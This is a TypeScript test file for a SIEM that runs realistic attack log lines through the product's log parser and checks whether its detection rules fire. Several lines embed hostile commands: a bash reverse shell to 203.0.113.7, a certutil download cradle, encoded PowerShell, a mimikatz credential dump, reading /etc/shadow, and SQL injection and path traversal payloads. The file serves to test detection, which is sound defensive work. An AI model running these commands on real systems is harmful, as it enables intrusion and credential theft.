// ── Detection efficacy: do real attacks actually raise an alert? ─────────────
//
// Every other test in this repo proves the engine is FAST or CONSISTENT. This
// one asks the only question a customer cares about: if a real attack lands in
// the log stream, does a rule fire? It walks the true protection path —
//     raw vendor line → parseLogLine (the real ingest parser) → correlation
// — because that is what production does. Matching a hand-built object with a
// tidy `message` proves nothing: the parser REPLACES the message with a terse
// summary, and rules that only read `message` never see the attack payload.
//
// Each scenario is a real-world log line for a technique the shipped rule set
// claims to cover. A scenario is DETECTED when ≥1 correlation rule matches the
// parsed event.
//
// Run: tsx tests/detection-efficacy.test.ts   (needs DATABASE_URL)

import { ensureRulesLoaded, _fullScanMatchIds } from "../server/realtimePipeline";
import { parseLogLine } from "../server/logParsers";
import type { BatchLogEntry } from "../server/batchLogWriter";

interface Scenario { technique: string; desc: string; line: string }

// Attack lines in the wire format the SIEM actually receives them in.
const SCENARIOS: Scenario[] = [
  { technique: "T1110", desc: "SSH brute force / failed password", line: "<38>Jul  2 10:15:42 web01 sshd[1234]: Failed password for root from 203.0.113.7 port 55234 ssh2" },
  { technique: "T1110", desc: "Windows failed logon 4625", line: "<13>Jul  2 10:15:42 DC01 Microsoft-Windows-Security-Auditing: 4625 An account failed to log on. Account Name: administrator Source Network Address: 198.51.100.9 Logon Type: 3" },
  { technique: "T1078", desc: "Successful login after failures", line: "<38>Jul  2 10:16:02 web01 sshd[1240]: Accepted password for root from 203.0.113.7 port 55240 ssh2" },
  { technique: "T1548", desc: "Sudo privilege escalation to root shell", line: "<85>Jul  2 10:17:01 web01 sudo: attacker : TTY=pts/0 ; PWD=/home/attacker ; USER=root ; COMMAND=/bin/bash" },
  { technique: "T1003", desc: "Credential dumping — /etc/shadow read", line: "<85>Jul  2 10:17:30 web01 sudo: attacker : TTY=pts/0 ; USER=root ; COMMAND=/bin/cat /etc/shadow" },
  { technique: "T1003", desc: "Mimikatz credential dump", line: "<13>Jul  2 10:18:00 WIN01 Sysmon: Process Create: Image: C:\\Users\\Public\\mimikatz.exe CommandLine: mimikatz.exe sekurlsa::logonpasswords User: CORP\\admin" },
  { technique: "T1059.001", desc: "Encoded PowerShell execution", line: "<13>Jul  2 10:19:00 WIN01 Sysmon: Process Create: Image: powershell.exe CommandLine: powershell.exe -nop -w hidden -enc SQBFAFgAKABOAGUAdwAtAE8AYgBqAGUAYwB0ACAA" },
  { technique: "T1105", desc: "certutil download cradle", line: "<13>Jul  2 10:20:00 WIN01 Sysmon: Process Create: Image: certutil.exe CommandLine: certutil.exe -urlcache -split -f http://203.0.113.7/beacon.exe C:\\Windows\\Temp\\beacon.exe" },
  { technique: "T1021.002", desc: "PsExec lateral movement", line: "<13>Jul  2 10:21:00 DC01 Microsoft-Windows-Security-Auditing: 7045 A service was installed in the system. Service Name: PSEXESVC Service File Name: %SystemRoot%\\PSEXESVC.exe" },
  { technique: "T1070.001", desc: "Windows event log cleared", line: "<13>Jul  2 10:22:00 DC01 Microsoft-Windows-Eventlog: 1102 The audit log was cleared. Account Name: attacker" },
  { technique: "T1070.004", desc: "Linux log truncation / anti-forensics", line: "<85>Jul  2 10:22:30 web01 bash: attacker : COMMAND=/bin/sh -c 'truncate -s 0 /var/log/auth.log'" },
  { technique: "T1486", desc: "Ransomware mass file rename", line: "<13>Jul  2 10:23:00 FS01 Sysmon: File created: C:\\Share\\Finance\\Q2-report.xlsx.lockbit by process C:\\Users\\Public\\enc.exe" },
  { technique: "T1190", desc: "SQL injection in web request", line: '<14>Jul  2 10:24:00 web01 nginx: 203.0.113.7 - - [02/Jul/2026:10:24:00 +0000] "GET /search?q=1%27+UNION+SELECT+username,password+FROM+users-- HTTP/1.1" 200 4213' },
  { technique: "T1190", desc: "Path traversal attempt", line: '<14>Jul  2 10:24:30 web01 nginx: 203.0.113.7 - - [02/Jul/2026:10:24:30 +0000] "GET /../../../../etc/passwd HTTP/1.1" 404 162' },
  { technique: "T1059.004", desc: "Reverse shell via bash", line: "<85>Jul  2 10:25:00 web01 bash: www-data : COMMAND=/bin/bash -i >& /dev/tcp/203.0.113.7/4444 0>&1" },
  { technique: "T1562.001", desc: "Security tooling disabled", line: "<13>Jul  2 10:26:00 WIN01 Sysmon: Process Create: CommandLine: powershell.exe Set-MpPreference -DisableRealtimeMonitoring $true" },
  { technique: "T1136", desc: "Suspicious account creation", line: "<13>Jul  2 10:27:00 DC01 Microsoft-Windows-Security-Auditing: 4720 A user account was created. New Account Name: svc_backup2 Creator: attacker" },
  { technique: "T1098", desc: "Privileged group membership added", line: "<13>Jul  2 10:27:30 DC01 Microsoft-Windows-Security-Auditing: 4728 A member was added to a security-enabled global group. Group Name: Domain Admins Member: svc_backup2" },
  { technique: "T1046", desc: "Port scan / firewall mass deny", line: "<134>Jul  2 10:28:00 fw01 kernel: IPTABLES-DENY: IN=eth0 SRC=203.0.113.7 DST=10.0.0.5 PROTO=TCP SPT=44321 DPT=445" },
  { technique: "T1071", desc: "C2 beacon to known-bad host", line: "<14>Jul  2 10:29:00 proxy01 squid: 10.0.0.5 TCP_MISS/200 CONNECT evil-c2-domain.top:443 - HIER_DIRECT/203.0.113.7" },
  { technique: "T1053", desc: "Scheduled task persistence", line: "<13>Jul  2 10:30:00 WIN01 Sysmon: Process Create: CommandLine: schtasks.exe /create /sc minute /mo 5 /tn Updater /tr C:\\Users\\Public\\beacon.exe" },
  { technique: "T1055", desc: "Process injection", line: "<13>Jul  2 10:31:00 WIN01 Sysmon: CreateRemoteThread detected: Source: C:\\Users\\Public\\loader.exe Target: lsass.exe" },
  { technique: "T1552", desc: "Cloud credential access — AWS root console login", line: '{"eventVersion":"1.08","eventSource":"signin.amazonaws.com","eventName":"ConsoleLogin","userIdentity":{"type":"Root"},"sourceIPAddress":"203.0.113.7","responseElements":{"ConsoleLogin":"Success"}}' },
  { technique: "T1098", desc: "Cloud IAM policy attached to user", line: '{"eventVersion":"1.08","eventSource":"iam.amazonaws.com","eventName":"AttachUserPolicy","userIdentity":{"userName":"attacker"},"sourceIPAddress":"203.0.113.7","requestParameters":{"policyArn":"arn:aws:iam::aws:policy/AdministratorAccess"}}' },
  { technique: "T1530", desc: "S3 bucket made public", line: '{"eventVersion":"1.08","eventSource":"s3.amazonaws.com","eventName":"PutBucketAcl","sourceIPAddress":"203.0.113.7","requestParameters":{"bucketName":"corp-secrets","x-amz-acl":"public-read"}}' },
];

(async () => {
  const ok = await ensureRulesLoaded(60_000);
  if (!ok) { console.error("rules failed to load"); process.exit(1); }

  const detected: Scenario[] = [];
  const missed: Scenario[] = [];

  for (const s of SCENARIOS) {
    const p: any = parseLogLine(s.line);
    const ev = {
      tenantId: "default",
      source: p.source ?? "unknown",
      level: p.level ?? "info",
      category: p.category ?? "general",
      message: p.message ?? "",
      sourceIp: p.sourceIp,
      destinationIp: p.destinationIp,
      user: p.user,
      action: p.action,
      protocol: p.protocol,
      rawPayload: { raw: s.line, parserUsed: p.parserUsed },
      timestamp: new Date(),
    } as unknown as BatchLogEntry;
    if (_fullScanMatchIds(ev).size > 0) detected.push(s);
    else missed.push({ ...s, line: `${s.line.slice(0, 80)} | parsed.message="${String(p.message).slice(0, 70)}"` });
  }

  const pct = (100 * detected.length / SCENARIOS.length).toFixed(0);
  console.log("═══════════════════════════════════════════════════════════");
  console.log(`  Attack scenarios detected: ${detected.length}/${SCENARIOS.length} (${pct}%)`);
  console.log("═══════════════════════════════════════════════════════════");
  if (missed.length) {
    console.log("\nMISSED (no rule fired on a real attack):");
    for (const m of missed) console.log(`  ✗ ${m.technique} — ${m.desc}`);
  }
  if (detected.length) {
    console.log("\nDetected:");
    for (const d of detected) console.log(`  ✓ ${d.technique} — ${d.desc}`);
  }

  // Gate: this is a protection floor. Ratchet it up as coverage improves; never
  // let it fall. A SIEM that misses most of these is not protecting anyone.
  const FLOOR = Number(process.env.EFFICACY_FLOOR ?? "25");
  if (detected.length < FLOOR) {
    console.error(`\n❌ Detection efficacy ${detected.length}/${SCENARIOS.length} is below the required floor of ${FLOOR}`);
    process.exit(1);
  }
  console.log(`\n✅ Detection efficacy ${detected.length}/${SCENARIOS.length} (floor ${FLOOR})`);
  process.exit(0);
})();
